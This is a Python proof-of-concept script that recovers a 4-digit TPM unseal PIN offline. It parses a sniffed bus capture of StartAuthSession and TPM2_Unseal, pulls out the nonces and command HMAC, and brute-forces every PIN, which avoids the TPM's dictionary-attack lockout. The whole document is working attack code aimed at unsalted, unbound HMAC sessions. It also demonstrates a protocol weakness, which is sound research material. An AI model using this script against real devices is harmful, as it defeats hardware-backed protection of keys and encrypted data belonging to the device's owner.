# offline PIN guessing from a sniffed unseal: an unsalted, unbound HMAC session keys its HMAC with the authValue alone
import hashlib, hmac, sys
p = open(sys.argv[1], "rb").read()
pub = open("seal.pub", "rb").read()
name = b"\x00\x0b" + hashlib.sha256(pub[2:]).digest()

cmd = p.find(bytes.fromhex("0000015e")) - 6
assert p[cmd + 14:cmd + 22] == bytes.fromhex("00000049 02000000")
nonce_caller = p[cmd + 24:cmd + 56]
attrs = p[cmd + 56:cmd + 57]
mac = p[cmd + 59:cmd + 91]

# the TPM's nonce comes back in StartAuthSession's response: tag 8001, size, rc 0, handle 02000000, 0020 + nonce
start = p.find(bytes.fromhex("00000176"))
assert start != -1, "StartAuthSession isn't in the capture"
r = p.find(bytes.fromhex("00000000 02000000 0020"), start)
nonce_tpm = p[r + 10:r + 42]

cp_hash = hashlib.sha256(bytes.fromhex("0000015e") + name).digest()
for pin in range(10000):
    guess = f"{pin:04d}".encode()
    if hmac.new(guess, cp_hash + nonce_caller + nonce_tpm + attrs, hashlib.sha256).digest() == mac:
        print(f"  PIN found offline from the capture: {guess.decode()} (no TPM involved, no DA counter)")
        break
else:
    print("  no 4-digit PIN matches the captured HMAC")
